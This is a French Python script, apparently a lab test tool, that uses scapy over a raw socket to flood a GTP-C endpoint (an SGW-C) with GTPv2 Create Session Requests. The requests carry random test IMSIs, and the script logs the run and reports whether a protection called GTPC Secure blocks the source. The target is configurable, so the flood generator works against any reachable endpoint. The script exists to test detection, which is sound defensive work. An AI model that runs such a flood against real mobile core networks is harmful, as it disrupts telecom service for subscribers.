#!/usr/bin/env python3
"""
Laboratoire GTPC Secure — scénario CSR flood SANS usurpation.

Outil de TEST : il injecte un flot de Create Session Request pour éprouver le
système de détection. Il ne fait pas partie du système de protection.

Nouveauté : lorsque GTPC Secure bloque la source en cours d'attaque, le noyau
refuse l'envoi (erreur « Operation not permitted »). Le script détecte ce cas
et l'affiche proprement — « attaque stoppée par la protection » — au lieu de
s'arrêter sur une erreur Python.
"""
import json
import os
import random
import socket
import sys
import time
from pathlib import Path

from scapy.contrib.gtp_v2 import (
    GTPHeader, GTPV2CreateSessionRequest, IE_IMSI, IE_APN, IE_RAT,
    IE_ServingNetwork, IE_PDN_type, IE_PAA, IE_FTEID, IE_AMBR,
    IE_APN_Restriction, IE_SelectionMode, IE_BearerContext,
    IE_EPSBearerID, IE_Bearer_QoS,
)
from scapy.layers.inet import IP, UDP


# ============================================================
# Configuration
# ============================================================
SOURCE_ATTAQUANT = os.getenv("GTPC_ATTACK_SOURCE", "172.22.0.1")
TARGET_SGWC = os.getenv("GTPC_SGWC_IP", "172.22.0.5")
PORT = int(os.getenv("GTPC_PORT", "2123"))
DUREE_SEC = float(sys.argv[1] if len(sys.argv) > 1 else os.getenv("ATTACK_DURATION", "20"))
DEBIT_CSR = float(sys.argv[2] if len(sys.argv) > 2 else os.getenv("ATTACK_RATE", "50"))

SEED_ENV = os.getenv("LAB_SEED")
LOG_FILE = Path(os.getenv("LAB_ATTACK_LOG", "lab_attack_events.jsonl"))
SCENARIO = "CSR_FLOOD_NO_SPOOF"

seed = int(time.time())
if SEED_ENV:
    try:
        seed = int(SEED_ENV)
    except ValueError:
        seed = 12345
rng = random.Random(seed)

if DUREE_SEC <= 0:
    raise ValueError("La durée doit être supérieure à 0 seconde.")
if DEBIT_CSR <= 0:
    raise ValueError("Le débit CSR doit être supérieur à 0.")


# ============================================================
# Journalisation
# ============================================================
def log_event(event_type, detail):
    entree = {
        "timestamp": time.time(),
        "heure": time.strftime("%Y-%m-%d %H:%M:%S"),
        "scenario": SCENARIO,
        "type": event_type,
        "source_ip": SOURCE_ATTAQUANT,
        "destination_ip": TARGET_SGWC,
        "gtp_port": PORT,
        "debit_cible_csr_s": DEBIT_CSR,
        "duree_cible_sec": DUREE_SEC,
        **detail,
    }
    with LOG_FILE.open("a", encoding="utf-8") as f:
        f.write(json.dumps(entree, ensure_ascii=False) + "\n")


# ============================================================
# Génération d'un IMSI de laboratoire (suffixe aléatoire)
# ============================================================
def generer_imsi():
    suffixe = rng.randint(10_000_000, 99_999_999)
    return f"0010100{suffixe:08d}"


# ============================================================
# Construction du Create Session Request
# ============================================================
def paquet_create(imsi):
    bearer = IE_BearerContext(IE_list=[
        IE_EPSBearerID(EBI=5),
        IE_Bearer_QoS(PCI=1, PriorityLevel=15, PVI=0, QCI=9,
                      MaxBitRateForUplink=50_000_000, MaxBitRateForDownlink=100_000_000,
                      GuaranteedBitRateForUplink=0, GuaranteedBitRateForDownlink=0),
    ])
    ies = [
        IE_IMSI(IMSI=imsi),
        IE_RAT(RAT_type=6),
        IE_ServingNetwork(MCC="001", MNC="01"),
        IE_PDN_type(PDN_type=1),
        IE_PAA(PDN_type=1, ipv4="0.0.0.0"),
        IE_APN(APN="internet"),
        IE_SelectionMode(SelectionMode=0),
        IE_FTEID(InterfaceType=10, ipv4=SOURCE_ATTAQUANT),
        IE_AMBR(AMBR_Uplink=50_000_000, AMBR_Downlink=100_000_000),
        IE_APN_Restriction(APN_Restriction=0),
        bearer,
    ]
    return (IP(src=SOURCE_ATTAQUANT, dst=TARGET_SGWC)
            / UDP(dport=PORT)
            / GTPHeader(teid=0)
            / GTPV2CreateSessionRequest(IE_list=ies))


# ============================================================
# Socket RAW et envoi
# ============================================================
def creer_socket():
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    return sock


def envoyer(sock, paquet):
    sock.sendto(bytes(paquet), (TARGET_SGWC, 0))


# ============================================================
# Campagne d'attaque
# ============================================================
def executer():
    intervalle = 1.0 / DEBIT_CSR
    total_envoye = 0
    bloque = False
    debut = time.perf_counter()
    prochaine_envoi = debut
    sock = creer_socket()

    log_event("ATTACK_START", {
        "message_type": "Create Session Request",
        "description": "Début d'une campagne CSR flood sans usurpation d'adresse IP.",
        "spoofing": False, "seed": seed,
    })

    print("\n"
          "====================================================\n"
          " GTPC Secure - LABORATOIRE\n"
          " Scénario : CSR FLOOD SANS SPOOFING\n"
          "====================================================", flush=True)
    print(f"Source réelle       : {SOURCE_ATTAQUANT}", flush=True)
    print(f"Destination         : {TARGET_SGWC}:{PORT}", flush=True)
    print(f"Durée               : {DUREE_SEC:.1f} s", flush=True)
    print(f"Débit cible         : {DEBIT_CSR:.1f} CSR/s", flush=True)
    print("Usurpation IP       : NON", flush=True)
    print("----------------------------------------------------", flush=True)

    try:
        while True:
            maintenant = time.perf_counter()
            elapsed = maintenant - debut
            if elapsed >= DUREE_SEC:
                break
            if maintenant < prochaine_envoi:
                time.sleep(min(prochaine_envoi - maintenant, 0.002))
                continue

            paquet = paquet_create(generer_imsi())
            try:
                envoyer(sock, paquet)
            except PermissionError:
                # Le noyau refuse l'envoi : une règle iptables bloque la source.
                # C'est GTPC Secure qui vient de couper l'attaque.
                bloque = True
                break

            total_envoye += 1
            prochaine_envoi += intervalle

            if total_envoye == 1 or total_envoye % 50 == 0:
                debit_reel = total_envoye / max(elapsed, 0.001)
                print(f"[attack_no_spoof] CSR={total_envoye} | débit réel={debit_reel:.1f}/s", flush=True)

    except KeyboardInterrupt:
        print("\nInterruption manuelle de la campagne.", flush=True)
    finally:
        sock.close()

    duree_reelle = time.perf_counter() - debut
    debit_reel = total_envoye / max(duree_reelle, 0.001)

    log_event("ATTACK_BLOCKED" if bloque else "ATTACK_END", {
        "message_type": "Create Session Request",
        "paquets_envoyes": total_envoye,
        "duree_reelle_sec": round(duree_reelle, 3),
        "debit_reel_csr_s": round(debit_reel, 2),
        "bloque_par_protection": bloque,
        "spoofing": False,
    })

    print("\n====================================================", flush=True)
    if bloque:
        print(" ATTAQUE STOPPÉE PAR GTPC SECURE", flush=True)
        print("====================================================", flush=True)
        print(f"La source {SOURCE_ATTAQUANT} a été bloquée en cours d'attaque.", flush=True)
        print("Les paquets ne passent plus : la protection a coupé la source.", flush=True)
        print(f"Paquets passés avant blocage : {total_envoye}", flush=True)
        print(f"Temps avant blocage          : {duree_reelle:.2f} s", flush=True)
    else:
        print(" Campagne terminée (durée écoulée).", flush=True)
        print("====================================================", flush=True)
        print(f"Paquets envoyés     : {total_envoye}", flush=True)
        print(f"Durée réelle        : {duree_reelle:.2f} s", flush=True)
        print(f"Débit réel          : {debit_reel:.2f} CSR/s", flush=True)
    print(f"Journal             : {LOG_FILE}", flush=True)
    print("====================================================", flush=True)


if __name__ == "__main__":
    executer()